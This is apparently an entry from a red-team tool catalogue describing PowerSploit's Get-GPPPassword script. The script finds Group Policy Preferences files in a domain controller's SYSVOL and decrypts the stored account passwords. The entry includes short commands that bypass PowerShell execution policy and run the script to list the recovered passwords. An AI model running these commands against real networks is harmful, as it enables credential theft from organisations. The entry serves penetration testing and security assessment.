---
name: "Get-GPPPassword"
url: "https://github.com/PowerShellMafia/PowerSploit/blob/master/Exfiltration/Get-GPPPassword.ps1"
tagline: "Windows password extraction"
order: 6
added: 2022-12-30
---

Get-GPPPassword is a PowerShell script part of the PowerSploit toolkit, it is designed to retrieve passwords for local accounts that are created and managed using Group Policy Preferences (GPP).

Get-GPPPassword works by searching the SYSVOL folder on the domain controller for any GPP files that contain password information. Once it finds these files, it decrypts the password information and displays it to the user.

**Install:** 

Follow the PowerSploit [installation instructions](https://github.com/A-poc/RedTeam-Tools#powersploit) from this tool sheet.

```bash
powershell.exe -ep bypass
Import-Module PowerSploit
```

**Usage:** 

```bash
# Get all passwords with additional information
Get-GPPPassword

# Get list of all passwords
Get-GPPPassword | ForEach-Object {$_.passwords} | Sort-Object -Uniq
```

![image](https://user-images.githubusercontent.com/100603074/210089230-6a61579b-849d-4175-96ec-6ea75e001038.png)
